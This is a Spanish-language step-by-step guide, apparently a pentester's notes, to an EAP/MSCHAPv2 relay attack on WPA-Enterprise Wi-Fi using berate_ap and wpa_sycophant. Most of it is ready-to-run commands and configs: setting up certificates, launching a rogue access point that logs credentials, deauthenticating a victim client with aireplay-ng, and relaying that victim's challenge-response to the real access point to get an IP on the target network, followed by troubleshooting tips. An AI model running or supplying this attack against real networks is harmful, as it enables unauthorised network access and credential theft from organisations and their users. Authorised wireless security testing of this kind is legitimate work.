# berate_ap + wpa_sycophant — EAP Relay Attack

## Concepto

Relay EAP permite autenticarse en una red WPA-Enterprise SIN conocer la password.
El atacante retransmite la autenticacion MSCHAPv2 de un cliente victima al AP real.

```
Victima → Rogue AP (berate_ap/hostapd-mana) → relay → wpa_sycophant → AP Real
          Canal diferente                                Canal original
```

Resultado: wpa_sycophant queda autenticado en el AP real con la identidad de la victima.

## Requisitos

- 3 interfaces WiFi: wlan0mon (deauth), wlan1 (rogue AP), wlan3 (sycophant)
- berate_ap: https://github.com/sensepost/berate_ap (wrapper de hostapd-mana)
- wpa_sycophant: https://github.com/sensepost/wpa_sycophant (wpa_supplicant parcheado)
- Certificados EAP (reales del objetivo = mayor tasa de exito)

## Setup Paso a Paso

### 1. Preparar certificados

```bash
# Opcion A: Usar certs reales del objetivo (maximo exito)
# Si tienes acceso al CA del servidor RADIUS:
mkdir -p /tmp/berate-certs
cp ca.crt /tmp/berate-certs/hostapd.ca.pem
cp server.crt /tmp/berate-certs/hostapd.cert.pem
cp server.key /tmp/berate-certs/hostapd.key.pem
openssl dhparam -out /tmp/berate-certs/hostapd.dh.pem 2048

# Opcion B: Sin --eap-cert-path, berate_ap genera certs (requiere stdin interactivo)
```

### 2. Config wpa_sycophant

```bash
cat > /tmp/sycophant.conf << 'EOF'
network={
  ssid="SSID_OBJETIVO"
  scan_ssid=1
  key_mgmt=WPA-EAP
  identity=""
  anonymous_identity=""
  password=""
  eap=PEAP
  phase1="crypto_binding=0 peaplabel=0"
  phase2="auth=MSCHAPV2"
  bssid_blacklist=AA:BB:CC:DD:EE:FF
}
EOF
# bssid_blacklist = MAC del rogue AP (para que sycophant NO se conecte a si mismo)
```

### 3. Lanzar ataque (4 shells)

```bash
# SHELL 1: Rogue AP con relay
# IMPORTANTE: --wpa-sycophant es OBLIGATORIO (activa enable_sycophant=1)
# IMPORTANTE: NO usar --mana-eapsuccess (cortocircuita el relay)
cd /path/to/berate_ap/
./berate_ap --eap --mana-wpe --wpa-sycophant \
  --eap-cert-path /tmp/berate-certs \
  --mana-credout /tmp/relay-creds.log \
  -n --no-haveged --no-dnsmasq \
  -c 36 wlan1 SSID_OBJETIVO

# SHELL 2: Sycophant (relay al AP real)
cd /path/to/wpa_sycophant/
./wpa_sycophant.sh -c /tmp/sycophant.conf -i wlan3
# Debe mostrar "Set MANA to relay"

# SHELL 3: Deauth (BURSTS, no continuo)
# CRITICO: Usar bursts (-0 5) NO continuo (-0 0)
# Deauth continuo interfiere con la conexion del sycophant al AP real
aireplay-ng -0 5 wlan0mon -a [BSSID_REAL] -c [MAC_CLIENTE]
# Repetir si necesario

# SHELL 4: DHCP (despues de que sycophant muestre "Authentication succeeded")
dhclient wlan3 -v
```

## Flujo del Relay

```
1. Victima deautenticada del AP real → se conecta al rogue AP
2. Rogue AP: recibe EAP Identity (ej: DOMAIN\user)
3. hostapd-mana escribe identity en /tmp/SYCOPHANT_STATE
4. wpa_sycophant conecta al AP real con la identity de la victima
5. AP real envia MSCHAPv2 CHALLENGE → sycophant lo escribe en /tmp/CHALLENGE
6. hostapd-mana lee CHALLENGE y lo envia a la victima
7. Victima responde con NT-Response → hostapd-mana escribe en /tmp/RESPONSE
8. wpa_sycophant envia RESPONSE al AP real
9. AP real valida → wpa_sycophant AUTENTICADO
10. dhclient → IP en la red objetivo
```

## Archivos de Estado del Relay

| Archivo | Contenido |
|---------|-----------|
| `/tmp/SYCOPHANT_STATE` | Estado: I=Idle, C=Challenge, Z=Complete |
| `/tmp/CHALLENGE` | MSCHAPv2 challenge del AP real |
| `/tmp/RESPONSE` | NT-Response de la victima |
| `/tmp/CHALLENGE_LOCK` | Lock file para sincronizacion |
| `/tmp/RESPONSE_LOCK` | Lock file para sincronizacion |

## Flags Criticos de berate_ap

| Flag | Efecto | Obligatorio |
|------|--------|-------------|
| `--eap` | Modo Enterprise (EAP) | Si |
| `--mana-wpe` | Captura credenciales WPE | Si |
| `--wpa-sycophant` | Activa relay (`enable_sycophant=1`) | Si para relay |
| `--eap-cert-path DIR` | Directorio con certs (evita generacion interactiva) | Recomendado |
| `--mana-credout FILE` | Archivo de salida para credenciales | Recomendado |
| `--mana-eapsuccess` | Siempre enviar EAP-Success | **NO usar con relay** |
| `--no-dnsmasq` | Sin DHCP/DNS en el rogue AP | Util si conflictos |
| `-n` | Sin NAT/internet sharing | Si no necesitas internet |
| `-c CHAN` | Canal del rogue AP (diferente del real) | Recomendado |

## Errores Comunes y Soluciones

### SYCOPHANT_STATE queda en "I" (Idle)
```
Causa 1: --wpa-sycophant no fue usado → enable_sycophant=1 no esta en config
  Fix: Verificar hostapd.conf generado contiene enable_sycophant=1

Causa 2: --mana-eapsuccess activo → auth completa sin relay
  Fix: NO usar --mana-eapsuccess cuando se hace relay

Causa 3: Cliente no completa PEAP tunnel (cert desconfianza)
  Fix: Usar certificados reales del objetivo
```

### "Authentication timed out" en sycophant
```
Causa: Deauth continuo interfiere con conexion sycophant → AP real
  Fix: Usar deauth en BURSTS (-0 5), no continuo (-0 0)
        Detener deauth una vez que victima conecte al rogue
```

### wpa_sycophant no encuentra AP real
```
Causa: bssid_blacklist incorrecto → sycophant se conecta al rogue
  Fix: bssid_blacklist debe ser la MAC del rogue (virtual AP: ap1/ap2/apN)
       Verificar MAC en output de berate_ap: "hwaddr XX:XX:XX:XX:XX:XX"
```

### berate_ap: "Error making certificate request"
```
Causa: Sin --eap-cert-path, berate_ap genera certs interactivamente
  Fix: Pre-crear certs y usar --eap-cert-path /path/to/certs/
       Archivos necesarios: hostapd.cert.pem, hostapd.key.pem,
                           hostapd.ca.pem, hostapd.dh.pem
```

### wpa_sycophant: comando no encontrado
```
Causa: Script usa ruta relativa ./wpa_supplicant/wpa_supplicant
  Fix: Ejecutar SIEMPRE desde el directorio de wpa_sycophant:
       cd /path/to/wpa_sycophant && ./wpa_sycophant.sh -c config -i wlan3
```

## Verificacion de Exito

```bash
# 1. SYCOPHANT_STATE debe ser "Z"
cat /tmp/SYCOPHANT_STATE  # Z = relay completado

# 2. Sycophant log muestra "Authentication succeeded"
# "EAP-MSCHAPV2: Authentication succeeded"
# "CTRL-EVENT-CONNECTED"

# 3. Interface tiene IP
ip addr show wlan3  # inet X.X.X.X/24

# 4. Acceso a la red
curl http://GATEWAY_IP/
```
